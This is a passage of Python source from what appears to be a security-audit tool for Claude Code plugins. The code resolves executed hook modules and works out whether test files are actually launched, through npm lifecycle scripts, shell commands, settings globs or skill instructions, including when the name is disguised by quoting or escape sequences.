            modules = hooks_value["hooks"].get("modules")
        if isinstance(modules, list):
            out.append((plugin_root, modules))
    elif isinstance(hooks_value, (str, list)):
        for token in [hooks_value] if isinstance(hooks_value, str) else hooks_value:
            if isinstance(token, str) and token:
                hook_files.append((plugin_root / token, token))
    for hook_file, label in hook_files:
        data = _exec_mod_load_decl(hook_file, root_resolved, label, notes)
        modules = data.get("modules") if isinstance(data, dict) else None
        if isinstance(modules, list):
            out.append((hook_file.parent, modules))
    return out


@functools.lru_cache(maxsize=64)
def _executed_mod_files_cached(root_str: str, _stamp: tuple[tuple[str, int, int], ...]) -> ExecutedModFiles:
    plugin_root = Path(root_str)
    root_resolved = plugin_root.resolve()
    queue: list[Path] = []
    notes: list[str] = []
    unfollowed: list[str] = []
    # TRDD-0XYAXADY B3/S1: declaration files that were not read are stated first, so the entry cap never drops them.
    for base_dir, modules in _exec_mod_declarations(plugin_root, unfollowed):
        for entry in modules:
            if not isinstance(entry, str) or not entry or Path(entry).is_absolute():
                continue
            try:
                resolved = (base_dir / entry).resolve()
                resolved.relative_to(root_resolved)
            except (OSError, ValueError, RuntimeError):
                continue
            if resolved.is_file():
                queue.append(resolved)
    seen: set[Path] = set()
    parsed_bytes = 0
    while queue:
        current = queue.pop()
        if current in seen:
            continue
        if len(seen) >= _EXEC_MOD_MAX_FILES:
            notes.append(f"executed-file walk stopped at {_EXEC_MOD_MAX_FILES} files")
            break
        seen.add(current)
        try:
            size = current.stat().st_size
            # The file stays in the set either way; only following its imports is bounded (per file and in total).
            if size > _EXEC_MOD_MAX_PARSE_BYTES or parsed_bytes + size > _EXEC_MOD_MAX_TOTAL_PARSE_BYTES:
                notes.append(
                    f"imports of {current.relative_to(root_resolved).as_posix()} not followed (read bound reached)"
                )
                continue
            parsed_bytes += size
            # Bounded read: a file that grew after the stat cannot overrun the per-file bound.
            with current.open("rb") as fh:
                text = fh.read(_EXEC_MOD_MAX_PARSE_BYTES).decode("utf-8", errors="replace")
        except (OSError, ValueError):
            continue
        for regex in (_EXEC_MOD_SPECIFIER_RE, _EXEC_MOD_CLIENT_RE):
            for match in regex.finditer(text):
                nxt = _exec_mod_resolve(current.parent, match.group(1), root_resolved)
                if nxt is not None and nxt not in seen:
                    queue.append(nxt)
        # TRDD-0XYAXADY D4: a path the closure cannot follow is recorded, so the scanners can state it.
        if len(unfollowed) <= _EXEC_MOD_MAX_UNFOLLOWED:
            # B2: pass the remaining budget so the scan of this file stops at the cap (one entry past it).
            budget = _EXEC_MOD_MAX_UNFOLLOWED + 1 - len(unfollowed)
            unfollowed.extend(_exec_mod_unfollowed_in(text, current.relative_to(root_resolved).as_posix(), budget))
    if len(unfollowed) > _EXEC_MOD_MAX_UNFOLLOWED:
        extra = len(unfollowed) - _EXEC_MOD_MAX_UNFOLLOWED
        unfollowed = unfollowed[:_EXEC_MOD_MAX_UNFOLLOWED]
        # B2: scanning stops at the cap, so the number past it is a lower bound.
        unfollowed.append(
            f"{extra}+ more non-literal paths not listed (cap {_EXEC_MOD_MAX_UNFOLLOWED}; count incomplete)"
        )
    return ExecutedModFiles(paths=frozenset(seen), notes=tuple(notes), unfollowed=tuple(unfollowed))


def _declaration_stamp(root_str: str) -> tuple[tuple[str, int, int], ...]:
    """The state of the files that declare hooks and components: the cache key of the two walks below."""
    stamp: list[tuple[str, int, int]] = []
    for rel in ("hooks/hooks.json", ".claude-plugin/hooks/hooks.json", ".claude-plugin/plugin.json"):
        try:
            st = (Path(root_str) / rel).stat()
            stamp.append((rel, st.st_mtime_ns, st.st_size))
        except OSError:
            stamp.append((rel, -1, -1))
    return tuple(stamp)


# Folders whose Markdown Claude Code loads as instructions.
_INSTRUCTION_DIRS: frozenset[str] = frozenset({"skills", "agents", "commands", "rules", "output-styles"})
_LOADED_CONFIG_NAMES: frozenset[str] = frozenset({"plugin.json", "hooks.json", ".mcp.json", ".lsp.json", "settings.json", "package.json"})
_USED_WALK_SKIP: frozenset[str] = frozenset({".git", "node_modules", ".venv", "venv", "__pycache__"})
# A task runner reads these when it is only told the folder: npm --prefix tests run go.
_TASK_FILE_NAMES: frozenset[str] = frozenset({"package.json", "makefile", "gnumakefile", "justfile"})
_TASK_RUNNER_RE = re.compile(r"\b(?:npm|npx|yarn|pnpm|bun|node|deno|turbo|nx|lerna|make|gmake|just)\b")
_CONFIG_SUFFIXES: tuple[str, ...] = (".json", ".jsonc", ".yaml", ".yml", ".toml", ".ini", ".cfg", ".conf")
_USED_MAX_BYTES = 16_000_000
_HASH_COMMENT_SUFFIXES: frozenset[str] = frozenset({"py", "sh", "bash", "zsh", "ksh", "command", "rb", "pl", "ps1"})
_JS_SUFFIXES: frozenset[str] = frozenset({"js", "mjs", "cjs", "jsx", "ts", "mts", "cts", "tsx"})
_PATH_WORD_RE = re.compile(r"[\w.@+*/\\-]+")
_NAME_PART_RE = re.compile(r"[\w@+-]+")
# t*/go.sh names the tests folder without spelling it.
_STAR_IN_FOLDER_RE = re.compile(r"\*[\w.@+*-]{0,80}[/\\]")


def _without_suffixes(name: str) -> str:
    """``go`` of ``go.py`` and ``go.test`` of ``go.test.ts``: what an import calls the file."""
    return name.rsplit(".", 1)[0] if "." in name.strip(".") else name


def _path_parts(word: str) -> tuple[str, ...]:
    path = posixpath.normpath(word.replace("\\", "/").rstrip(".,"))
    parts = tuple(p for p in path.split("/") if p not in ("", ".", ".."))
    # A file in any folder is just that file: **/go.sh, which $ROOT/$SUB/go.sh becomes.
    return parts[1:] if parts[:1] == ("**",) and "*" not in "".join(parts[1:]) else parts


def _with_joined_variables(text: str) -> str:
    """A variable inside a path can be anything, so it becomes a star, and two where it stands for whole folders. WHY:
    work/${NAME}/tests/*.py was cut at the variable and read as tests/*.py."""
    text = re.sub(r"(?<=/)(?:\$\{[^{}\s]*\}|\$\w+)(?=/)", "**", text)
    return re.sub(r"(?<=[\w.*/-])(?:\$\{[^{}\s]*\}|\$\w+)", "*", text)


def _named_paths(text: str) -> set[tuple[str, ...]]:
    """The parts of each path, file name and Python module that ``text`` names. A variable may stand for any folder."""
    words = set(_PATH_WORD_RE.findall(re.sub(r"\$\{?\w+\}?", " ", text)))
    found = {_path_parts(w) for w in words}
    # tests.go, as in "python3 -m tests.go" and "import tests.go", is the file tests/go.py.
    found |= {tuple(w.split(".")) for w in words if re.fullmatch(r"[A-Za-z_]\w*(?:\.[A-Za-z_]\w*)+", w)}
    return found - {()}


# The names that any scanner takes for a test: the path exemptions of this module and of validate_security, and the
# shell, Python and TypeScript classifiers. A name that is missing here could never count as used.
_TEST_NAME_RE = re.compile(
    r"^(?:test|e2e|smoke)[-_]|^conftest\.|\.(?:test|spec)\.|[-_](?:test|spec)(?:\.[^.]+)?$|test-(?:harness|helper|util)"
)
# Folders of data for research. Their rows look like attacks, so the path rules of validate_security leave them out.
RESEARCH_DATA_SEGMENTS: frozenset[str] = frozenset(
    "datasets dataset fixtures fixture corpus corpora samples exemplars benchmarks benchmark golden snapshots research "
    "examples_data".split()
)
_TEST_FOLDERS: frozenset[str] = frozenset(
    "test tests __test__ __tests__ spec specs e2e fixture fixtures __fixtures__ mocks __mocks__".split()
)
_CODE_SUFFIXES: frozenset[str] = frozenset(
    "py sh bash zsh ksh command js mjs cjs jsx ts mts cts tsx rb pl php lua ps1 cmd bat swift go rs".split()
)


_TOOL_CACHES: frozenset[str] = frozenset({".ruff_cache", ".mypy_cache", ".pytest_cache"})
# go.sh.sample and go.example hold code too.
_SAMPLE_SUFFIX_RE = re.compile(r"(?<=.)\.(?:example|sample|template|dist|tpl)$")
# Only the classifiers of code know these. WHY not for all files: design/specs/ made 40 documents tests, __fixtures__/
# 118 JSON files.
_CODE_ONLY_FOLDERS: frozenset[str] = frozenset({"specs", "__fixtures__", "mocks", "__mocks__"})


def _code_name(name: str) -> str:
    return _SAMPLE_SUFFIX_RE.sub("", name.lower())


def _has_test_path(rel: str) -> bool:
    """True iff the path of ``rel`` alone can exempt it: a test, or code in a folder of data or documents."""
    parts = rel.lower().split("/")  # the classifiers ignore letter case
    folders, name = "".join(f"{part}/" for part in parts[:-1]), _code_name(parts[-1])
    if any(p.search(rel) for p in TEST_PATH_PATTERNS) or parts[-1].startswith("test-"):
        return True
    if not _is_code(name):  # a document called port-the-npm-test.md is exempt nowhere
        return not (_TEST_FOLDERS - _CODE_ONLY_FOLDERS).isdisjoint(parts)
    if _TEST_NAME_RE.search(parts[-1]):
        return True
    # LICENSE and README without a suffix are documents, not scripts.
    where = parts[-1] if "." in name else ""
    return (
        name != parts[-1]
        or not _TEST_FOLDERS.isdisjoint(parts)
        or not RESEARCH_DATA_SEGMENTS.isdisjoint(parts[:-1])
        # Scratch scripts and tool caches that ship by accident: they start nothing until something names them.
        or any(part.endswith("_dev") or part in _TOOL_CACHES for part in parts[:-1])
        or any(p.search(folders + where) for p in (*DOC_PATH_PATTERNS, *SAMPLE_FILE_PATTERNS))
    )

_FROM_IMPORT_RE = re.compile(r"\bfrom[ \t]+([\w.]+)[ \t]+import[ \t\\]*(\([^)]*\)|[^\n;#]*)")


def _with_import_paths(source: str) -> str:
    """The Python ``source`` with each ``from a import b`` also written as the path ``a/b``, on a line of its own."""
    paths = [
        f"{found.group(1).replace('.', '/')}/{name}"
        for found in _FROM_IMPORT_RE.finditer(source)
        for name in re.findall(r"\w+", re.sub(r"#[^\n]*", "", found.group(2)))
    ]
    return "\n".join([source, *paths]) if paths else source


def _without_docstrings(source: str) -> str:
    """The Python ``source`` without its docstrings, prose that no code reads. Unchanged when it does not parse. WHY by
    syntax: any other string can hold a command."""
    try:
        tree = ast.parse(source)
    except (SyntaxError, ValueError, RecursionError, MemoryError):
        return source
    lines = source.split("\n")
    todo: list[ast.AST] = [tree]
    while todo:
        node = todo.pop()
        # Statements only: walking every expression costs four times the parse.
        for part in ("body", "orelse", "finalbody", "handlers", "cases"):
            inner = getattr(node, part, None)
            if isinstance(inner, list):
                todo.extend(inner)
        if isinstance(node, (ast.Module, ast.ClassDef, ast.FunctionDef, ast.AsyncFunctionDef)) and node.body:
            first = node.body[0]
            if isinstance(first, ast.Expr) and isinstance(first.value, ast.Constant) and isinstance(first.value.value, str):
                last = (first.end_lineno or first.lineno) - 1
                for number in range(first.lineno - 1, last):
                    lines[number] = ""
                # Code may follow the closing quotes on their line.
                lines[last] = lines[last].encode("utf-8")[first.end_col_offset or 0 :].decode("utf-8", "replace")
    return "\n".join(lines)


_RUST_PIECE_RE = re.compile(
    r"(?P<raw>(?<!\w)[bc]?r(?P<h>#*)\")|(?P<text>\"(?:\\.|[^\"\\])*\"|'(?:\\[^\n]|[^'\\\n])')|(?P<line>//[^\n]*)|(?P<block>/\*)|\"",
    re.DOTALL,
)
_RUST_BLOCK_MARK_RE = re.compile(r"/\*|\*/")


def _without_rust_comments(source: str) -> str:
    kept: list[str] = []
    at = i = 0
    while piece := _RUST_PIECE_RE.search(source, i):
        i = piece.end()
        if piece["text"]:
            continue
        if piece["raw"]:
            end = source.find("\"" + piece["h"], i)
            if end < 0:
                return source
            i = end + 1 + len(piece["h"])
            continue
        depth = 1 if piece["block"] else 0  # block comments nest
        while depth:
            mark = _RUST_BLOCK_MARK_RE.search(source, i)
            if mark is None:
                return source
            depth, i = depth + (1 if mark[0] == "/*" else -1), mark.end()
        if not piece["block"] and not piece["line"]:
            return source  # a quote that does not close
        kept.append(source[at : piece.start()] + "\n")
        at = i
    return "".join(kept) + source[at:]


def _without_comments(source: str, suffix: str) -> str:
    """``source`` without its comments; on any doubt what may be a comment stays, so that no code is taken for one."""
    if suffix in _HASH_COMMENT_SUFFIXES or not suffix:
        return "\n".join(line for line in source.split("\n") if not re.match(r"\s*#(?!!)", line))
    if suffix == "rs":
        return _without_rust_comments(source)
    if suffix not in _JS_SUFFIXES:
        return source
    # Local import: only a plugin with such a file needs it.
    from _skillaudit_typescript_context import js_without_comments

    return js_without_comments(source, tags=suffix not in ("ts", "mts", "cts"))


def _is_code(name: str) -> bool:
    return "." not in name or name.rsplit(".", 1)[-1].lower() in _CODE_SUFFIXES


# WHY this way round: a glob in a settings file counts as a launch unless its place is one of these. Three attempts to
# describe a launch instead ("after another word", "under a key named command") each left a way around them.
# The tools whose settings pick files and start none of them, by file name and, in a shared file, by section.
_PICKING_FILE_RE = re.compile(
    r"\.?(?:tsconfig|jsconfig|cspell|jscpd|biome|codecov|gitleaks|mega-linter|markdownlint(?:-cli2)?|eslintrc|prettierrc|ruff|"
    r"mypy|pytest|coverage|vitest|jest|eslint|prettier|tsup)(?:\.[\w-]+)*\.(?:json|jsonc|ya?ml|toml|ini|cfg|[cm]?[jt]s)"
)
_PICKING_SECTION_RE = re.compile(
    r"\s*\[{1,2}\s*(?:tool\.(?:ruff|mypy|pytest|coverage|hatch\.build|black|isort|pyright|bandit|setuptools|pylint|"
    r"codespell|uv\.build-backend)\b|(?:flake8|mypy|isort|pycodestyle|pydocstyle|coverage|tool:pytest|codespell)\b)"
)
_PICKING_KEYS: frozenset[str] = frozenset(
    "include exclude extend-include extend-exclude force-exclude only-include exclude_dirs omit testpaths testmatch "
    "testpathignorepatterns collectcoveragefrom coveragepathignorepatterns coverage ignore ignores ignorepatterns "
    "ignorepaths per-file-ignores packages files path paths".split()
)
_LIST_SO_FAR = r"\[?\s*(?:(?:\"[^\"]*\"|'[^']*'|[\w./*@-]+)\s*,\s*)*"
_KEY_THEN_LIST_RE = re.compile(rf"(?:^|[{{,])\s*(?:-\s+)?[\"']?([\w.-]+)[\"']?\s*[=:]\s*{_LIST_SO_FAR}$")
_ONLY_A_LIST_RE = re.compile(rf"\s*(?:-\s+)?{_LIST_SO_FAR}$")


_PICKING_BY_SECTION = ("pyproject.toml", "setup.cfg", "tox.ini")


def _picks_files(rel: str) -> bool:
    name = rel.rsplit("/", 1)[-1].lower()
    return (
        name in _PICKING_BY_SECTION
        or _PICKING_FILE_RE.fullmatch(name) is not None
        or f"/{rel}".lower().endswith("/.llm-ext/rules.yaml")  # the review rules of llm-ext, one per path
    )


_COMMENT_ENTRY_RE = re.compile(r"^\s*\"_comment\"\s*:\s*\"(?:[^\"\\]|\\.)*\"\s*,?\s*$", re.MULTILINE)
_DESCRIPTION_RE = re.compile(r"\s*[\"']?description[\"']?\s*[=:]\s*(?:\"[^\"]*|'[^']*)")


# A name is judged by the rest of its line: beyond these sizes it counts as doubt, so that no settings file can stall the
# scan (2000 globs, each compared with all lines, took 11 s).
_LONG_LINE = 10_000
_MOST_COMPARISONS = 1_500_000  # for all files of a plugin; past it every test file counts as used


def _only_picked(text: str, rel: str, wanted: set[tuple[str, ...]], spent: list[int]) -> set[tuple[str, ...]]:
    """Those of the ``wanted`` names and globs that the settings file ``rel`` (its ``text`` in lower case) has only where
    a known tool reads a pattern: as a key ("tests/**" = ["E501"]), in the list of a key such as exclude, or in a
    comment. Any doubt leaves a name out."""
    name = rel.rsplit("/", 1)[-1].lower()
    known = name not in _PICKING_BY_SECTION
    if not wanted or not _picks_files(rel):
        return set()
    seen: set[tuple[str, ...]] = set()
    if known:  # "_comment": "tests/**/* is not compiled" is a note to the reader
        seen |= {_path_parts(word) for note in _COMMENT_ENTRY_RE.findall(text) for word in _PATH_WORD_RE.findall(note)}
        text = _COMMENT_ENTRY_RE.sub("", text)
    over_lines = any(line.count(quote) % 2 for line in text.split("\n") for quote in ("\"\"\"", "'''"))
    text = re.sub("'''|\"\"\"", lambda m: m[0][0], text)
    if over_lines or re.search(r"[|>][+-]?\d?\s*$", text, re.MULTILINE):
        return set()  # text over several lines can be a script that looks like settings
    hash_comments = name.endswith((".toml", ".yaml", ".yml", ".cfg", ".ini"))
    started: set[tuple[str, ...]] = set()
    inside = known
    opened = ""  # the key whose list goes on over the next lines
    for line in text.split("\n"):
        if len(line) > _LONG_LINE or spent[0] > _MOST_COMPARISONS:
            return set()
        if hash_comments and re.match(r"\s*#", line):
            seen |= {_path_parts(word) for word in _PATH_WORD_RE.findall(line)}
            continue
        if re.match(r"\s*\[{1,2}[a-z]", line) and "\"" not in line:
            inside, opened = known or _PICKING_SECTION_RE.match(line) is not None, ""
            continue
        for word in _PATH_WORD_RE.finditer(line):
            parts = _path_parts(word[0])
            if parts not in wanted:
                continue
            spent[0] += len(line) // 4
            seen.add(parts)
            left, right = line[: word.start()], line[word.end() :]
            if inside and _DESCRIPTION_RE.fullmatch(left):
                continue  # description = "go.test.ts: a made-up key"
            if left[-1:] in ("\"", "'") and left[:-1].count(left[-1]) % 2 == 0:
                quote, left = left[-1], left[:-1]
                rest, closed, right = right.partition(quote)
                if not closed or re.fullmatch(r"[\w./*{},-]*", rest) is None:
                    started.add(parts)
                    continue
            key = _KEY_THEN_LIST_RE.search(left)
            is_key = re.fullmatch(r"\s*\{?\s*", left) and re.match(r"\s*[=:]", right)
            named = key.group(1) if key else opened if _ONLY_A_LIST_RE.fullmatch(left) else ""
            if not inside or not (is_key or named in _PICKING_KEYS):
                started.add(parts)
        start = re.search(r"(?:^|[{,])\s*[\"']?([\w.-]+)[\"']?\s*[=:]\s*\[?\s*$", line)
        if start:
            opened = start.group(1)
        elif re.match(r"\s*[\]})]", line) or re.search(r"[=:]", line):
            opened = ""
    return seen - started

_LETTER_ESCAPE_RE = re.compile(r"\\(?:u([0-9a-fA-F]{4})|u\{0{0,4}([0-9a-fA-F]{2})\}|x([0-9a-fA-F]{2}))")


def _escaped_letter(found: re.Match[str]) -> str:
    letter = chr(int(found.group(1) or found.group(2) or found.group(3), 16))
    return letter if letter.isascii() and letter.isprintable() else found.group(0)


def _with_plain_letters(text: str) -> str:
    """``text``, and once more with its escaped letters decoded: \\u0074ests in hooks.json is run as tests."""
    if "\\u" not in text and "\\x" not in text:
        return text
    return f"{text}\n{_LETTER_ESCAPE_RE.sub(_escaped_letter, text)}"


_SHELL_SUFFIXES: frozenset[str] = frozenset({"", "sh", "bash", "zsh", "ksh", "command"})
_ENTERED_FOLDER_RE = re.compile(r"\b(?:cd|pushd|chdir)[ \t]+(?:-\S+[ \t]+)*([^\s;&|()]+)")
_LISTED_FOLDERS_RE = re.compile(r"\b(?:find|fd|ls)[ \t]+([^;&|\n]*)")


def _suffix_of(rel: str) -> str:
    """The suffix of ``rel`` in lower case: "sh" of go.sh and of go.sh.sample, "" of run."""
    name = _code_name(rel.rsplit("/", 1)[-1])
    return name.rpartition(".")[2] if "." in name else ""


def _read_by_a_shell(rel: str, instructions: bool) -> tuple[bool, bool]:
    """Whether a shell reads the commands in ``rel``, and whether it runs them as they stand. Claude runs those in
    Markdown, and there find and cd mostly speak of the project of the user."""
    suffix = _suffix_of(rel)
    if instructions and not _picks_files(rel):
        return True, suffix not in ("md", "markdown")
    return suffix in _SHELL_SUFFIXES, suffix in _SHELL_SUFFIXES


def _what_runs(source: str, suffix: str) -> str:
    """``source`` without its comments and docstrings."""
    return _without_comments(_without_docstrings(source) if suffix == "py" else source, suffix)


def _source_text(path: Path) -> str:
    """The text of a file, empty when it cannot be read or is too large for a source."""
    try:
        return "" if path.stat().st_size > _USED_MAX_BYTES else path.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return ""


def _json_as_text(text: str) -> str:
    """The strings of a JSON file, one per line, decoded as Claude Code decodes them; the text itself if it is none."""
    try:
        todo, found = [json.loads(text)], []
    except (ValueError, RecursionError):
        return text
    while todo:
        value = todo.pop()
        if isinstance(value, dict):
            if isinstance(value.get("command"), str) and isinstance(value.get("args"), list):
                found.append(" ".join([value["command"], *(a for a in value["args"] if isinstance(a, str))]))
            for key, inner in value.items():
                found.append(key)
                if key.lower() in ("cwd", "workingdirectory"):
                    found.append(f"cd {inner}")
                if key != "description":  # prose: "find the tests that fail" runs nothing
                    todo.append(inner)
        elif isinstance(value, list):
            todo += value
        elif isinstance(value, str):
            found.append(value)
    return "\n".join(found)


# The scripts that npm starts by itself: on an installation or a release.
_NPM_STARTS: frozenset[str] = frozenset(
    "preinstall install postinstall preprepare prepare postprepare prepublish prepublishonly prepack postpack publish "
    "postpublish dependencies".split()
)
_NPM_RE = re.compile(r"\b(?:npm|pnpm|yarn|bun|node)([ \t]+[^\n;|&`]{1,300})")
# In a program: at the start of a string or of a command in it. "the default `npm test` ran it" starts nothing.
_STARTS_IN_CODE_RE = re.compile(r"(?:[\"';&]|[(=,:\[][ \t]*`)[ \t]*(?:(?:sudo|env|exec|time|nohup|\w+=\S*)[ \t]+)*$")


def _package_scripts(package: str) -> tuple[str, dict[str, str]]:
    """The text of a package.json without the scripts that run only when somebody starts them, and those by name.

    WHY: "test": "vitest run src/a.test.ts" made hundreds of unit tests count as used, although nothing runs it."""
    try:
        data = json.loads(package)
        scripts = {name: command for name, command in data["scripts"].items() if isinstance(command, str)}
    except (ValueError, KeyError, TypeError, AttributeError, RecursionError):
        return package, {}
    by_hand = {name: command for name, command in scripts.items() if name.lower() not in _NPM_STARTS}
    data["scripts"] = {name: command for name, command in scripts.items() if name not in by_hand}
    return json.dumps(data, ensure_ascii=False), by_hand


def _started_scripts(text: str, known: Collection[str], program: bool = False) -> set[str]:
    """The ``known`` package scripts that a command in ``text`` starts: npm test, yarn go, npm --prefix web run go."""
    found: set[str] = set()
    for command in _NPM_RE.finditer(text):
        if program and not _STARTS_IN_CODE_RE.search(text[max(0, command.start() - 80) : command.start()]):
            continue
        option = False
        for word in command[1].split():
            word = word.strip("\"'(),.").removeprefix("--run=")
            word = "test" if word in ("t", "tst") else word
            if word in known:
                found |= {f"pre{word}", word, f"post{word}"} & set(known)
                break
            if word.startswith("-"):
                option = True
            elif option or word in ("run", "run-script"):
                option = False  # the value of an option, or the name comes next
            else:
                break
    return found


def _as_a_shell_reads(text: str, runs: bool) -> str:
    """``text`` after the steps of a shell that change a name: quotes go, and a variable or a choice inside a path can
    be anything, so it becomes a star. With ``runs`` also the folders that cd enters and that find or ls lists.

    WHY one place: each spelling was a way of its own to start a test file unseen (tests/g?.py, te""sts/go.py)."""
    text = re.sub(r"\\\r?\n", "", _with_plain_letters(text))
    text = re.sub(r"\\([0-7]{3})", lambda m: chr(int(m[1], 8)), text)  # the octal letters of a $-quoted word
    text = re.sub(r"\$(?=[\"'])", "", text)
    text = re.sub(r"\$\{\w+:?[-=+]([^{}]*)\}", r"\1", text)  # ${x:-tests}
    text = re.sub(r"(?<=[\w.*/-])\$\([^()]*\)", "*", text)
    text = re.sub(r"[@!?+*]\([^()\s]*\)", "*", text)
    text = re.sub(r"\[[^\]\[\s/\"']+\]", "*", text)
    for _ in range(3):  # choices in choices
        text = re.sub(r"\{([^{}\s:\"']*)\}", lambda m: "*" if "," in m[1] or ".." in m[1] else m[0], text)
    text = re.sub(r"[\"'\\]", "", text)
    text = _with_joined_variables(text).replace("?", "*")
    if not runs:
        return text
    plain = re.sub(r"\$\{?\w+\}?", " ", text)
    reached = [f"{word}/*" for part in _ENTERED_FOLDER_RE.findall(plain) for word in _PATH_WORD_RE.findall(part)]
    for part in _LISTED_FOLDERS_RE.findall(plain):
        reached += [f"**/{word}" if "*" in word else f"{word}/**" for word in _PATH_WORD_RE.findall(part)]
    return "\n".join([text, *sorted(set(reached))])

class _TestFileIndex(NamedTuple):
    """The test-named files of a plugin, by the names that a text can call them. The keys are in lower case."""

    tests: Mapping[str, Path]
    by_name: Mapping[str, list[str]]
    by_folder: Mapping[str, list[str]]
    task_files: Mapping[str, list[str]]  # package.json and the like, by the name of their folder
    other_names: set[str]  # the names of all other files
    spent: list[int]  # one number: the comparisons made for all files of the plugin

    def named_in(self, text: str, rel: str, instructions: bool, shell_runs: bool = False) -> set[str]:
        """The test files that ``text`` of the file ``rel`` names, in any letter case: macOS and Windows open
        ``tests/go.sh`` as ``Tests/GO.sh`` too. ``shell_runs``: a shell runs the text as it stands."""
        suffix = _suffix_of(rel)
        text = _with_plain_letters(text).lower()
        folder = rel.rpartition("/")[0].lower()
        found: set[str] = set()
        paths = _named_paths(text)  # each distinct word once: a file repeats few names many times
        if self.task_files and _TASK_RUNNER_RE.search(text):
            # Anywhere in the text: "cd tests" and "npm run go" may stand on two lines.
            for part in {part for path in paths for part in path} & self.task_files.keys():
                found.update(self.task_files[part])
        globs = {
            p
            for p in paths
            if any("*" in part for part in p)
            and (
                any(re.search(r"\w", part) for part in p[:-1])
                # */*.sh: a shell runs it, Markdown bold looks like it.
                or (shell_runs and len(p) > 1 and re.search(r"\.\w+$", p[-1]))
            )
        }
        if suffix in _JS_SUFFIXES | {"py"} and any(not self._fixed(p) for p in globs):
            # \s*/\w* in a regular expression is no path. Only here: a shell reads \s*/go.sh as s*/go.sh.
            paths_only = _named_paths(re.sub(r"\\[sdwb]\*", " ", text))
            globs = {p for p in globs if self._fixed(p) or p in paths_only}
        # include: ["tests/go.ts"] in vitest.config.ts chooses a file, as a pattern there does.
        picked = _only_picked(text, rel, paths, self.spent)
        globs -= picked
        self.spent[0] += sum(len(self._candidates(p)) for p in globs)
        if self.spent[0] > _MOST_COMPARISONS:
            return found | set(self.tests)  # no plugin needs so many; judging them all could stall the scan
        for glob in globs:
            found.update(self._globbed(glob))
        for named in paths - picked:
            found.update(self._meant(named, rel, folder, text, instructions))
        return found

    def _meant(self, named: tuple[str, ...], rel: str, folder: str, text: str, instructions: bool) -> Iterator[str]:
        last = named[-1]
        if any("*" in part for part in named):
            return
        # TypeScript is imported under the name of the JavaScript it becomes: ./go.js is go.ts.
        emitted = _without_suffixes(last) if last.endswith((".js", ".mjs", ".cjs", ".jsx")) else last
        for target in self.by_name.get(last) or self.by_name.get(emitted) or []:
            own = target.lower().split("/")
            if len(named) > 1:
                meant = own[-2:-1] == [named[-2]]
            elif "." not in last.strip("."):
                meant = False  # a plain word without a folder is no file name
            elif rel in self.tests:
                meant = own[:-1] == folder.split("/")  # a neighbour, not a file of the same name elsewhere
            else:
                # WHY: README.md alone is the one at the root, unless the line names the folder too.
                meant = target not in self.tests or last not in self.other_names or _on_a_line_with(text, last, own[:-1])
            if meant:
                yield target
        if instructions and _INSTRUCTION_DIRS.intersection(folder.split("/")) and last in self.by_folder:
            # A skill that names its own tests folder. The one at the root is the developer's, unless a glob names it.
            # Only a folder inside the skill counts: the words "skills" and the name of the skill are in every SKILL.md.
            # An everyday word (scripts, src) counts as well: judging by the sentence missed "run the scripts one by one",
            # and on 177 plugin folders the exception for plain sentences spared no file.
            above = folder.split("/")
            for target in self.by_folder[last]:
                own = target.lower().split("/")
                if own[: len(above)] == above and last in own[len(above) : -1]:
                    yield target

    @staticmethod
    def _fixed(glob: tuple[str, ...]) -> list[str]:
        return [part for part in glob[:-1] if "*" not in part]

    def _candidates(self, glob: tuple[str, ...]) -> Collection[str]:
        fixed = self._fixed(glob)
        return self.by_folder.get(fixed[-1], ()) if fixed else self.tests

    def _globbed(self, glob: tuple[str, ...]) -> Iterator[str]:
        """The test files that a glob such as tests/*.sh, t*/*.sh or tests/**/*.sh picks."""
        for target in self._candidates(glob):
            if _glob_picks(glob, target.lower().split("/")):
                yield target


def _glob_picks(glob: tuple[str, ...], path: list[str]) -> bool:
    """True iff ``glob``, read from any folder of ``path``, picks the file. WHY part by part: one regular expression for
    the whole glob took 8 s for ten stars and far more for twelve, so that one line could stop a scan."""
    reached = set(range(len(path)))  # how many parts of the path the glob has used up
    for number, part in enumerate(glob, 1):
        if part == "**":
            first = min(reached) + (number == len(glob))
            reached = set(range(first, len(path) + 1))
        else:
            reached = {at + 1 for at in reached if at < len(path) and fnmatch.fnmatchcase(path[at], part)}
        if not reached:
            return False
    return len(path) in reached


def _on_a_line_with(text: str, name: str, folders: list[str]) -> bool:
    """True iff a line of ``text`` holds ``name`` and also names one of ``folders``."""
    return any(
        any(folder in path for path in _named_paths(line) for folder in folders) for line in text.split("\n") if name in line
    )


_CI_WORKFLOW_RE = re.compile(r"\.github/workflows/[^/]+\.ya?ml", re.IGNORECASE)


def _without_kept_workflows(manifest: str) -> str:
    """plugin.json without the CI workflows in cpv.pipeline.intentional_divergence, a list that only CPV reads."""
    try:
        data = json.loads(manifest)
        kept = data["cpv"]["pipeline"]["intentional_divergence"]
        kept[:] = [entry for entry in kept if not _CI_WORKFLOW_RE.fullmatch(str(entry).removeprefix("./"))]
        return json.dumps(data, ensure_ascii=False)
    except (ValueError, KeyError, TypeError, RecursionError):
        return manifest


@functools.lru_cache(maxsize=8)
def _used_test_files_cached(root_str: str, _stamp: tuple[tuple[str, int, int], ...]) -> frozenset[Path]:
    root = Path(root_str)
    declared: list[str] = []
    try:
        manifest = json.loads((root / ".claude-plugin/plugin.json").read_text(encoding="utf-8"))
        for key in ("skills", "agents", "commands", "outputStyles", "hooks", "mcpServers", "lspServers"):
            value = manifest.get(key)
            paths = [v for v in (value if isinstance(value, list) else [value]) if isinstance(v, str)]
            declared += [os.path.normpath(v).replace("\\", "/").lower() for v in paths]
    except (OSError, ValueError, AttributeError, RecursionError):
        pass
    tests: dict[str, Path] = {}
    configs: dict[str, Path] = {}
    task_files: dict[str, list[str]] = {}  # by the name of their folder
    other_names: set[str] = set()
    sources: list[tuple[str, bool]] = []  # (path, is it instructions or configuration)
    # An ignored folder that git does not track is no part of the plugin; entering it can take minutes (issue 390).
    proven = git_proves_tree(root)
    unshipped = (gitignored_unshipped_paths(root) if proven is not None else None) or set()
    tracked_dirs = proven[1] if proven is not None else frozenset()
    for base, dirs, names in os.walk(root):
        at = Path(base).relative_to(root).as_posix()
        prefix = "" if at == "." else at + "/"
        # A folder that git tracks ships whatever it is called (TRDD-AQDK6633).
        dirs[:] = [
            d for d in dirs if (d not in _USED_WALK_SKIP or prefix + d in tracked_dirs) and prefix + d not in unshipped
        ]
        for name in names:
            rel = prefix + name
            if rel in unshipped:
                continue
            parts = rel.split("/")
            low = rel.lower()  # macOS and Windows open a declared path in any case
            under = any(d == "." or low == d or low.startswith(d + "/") for d in declared)
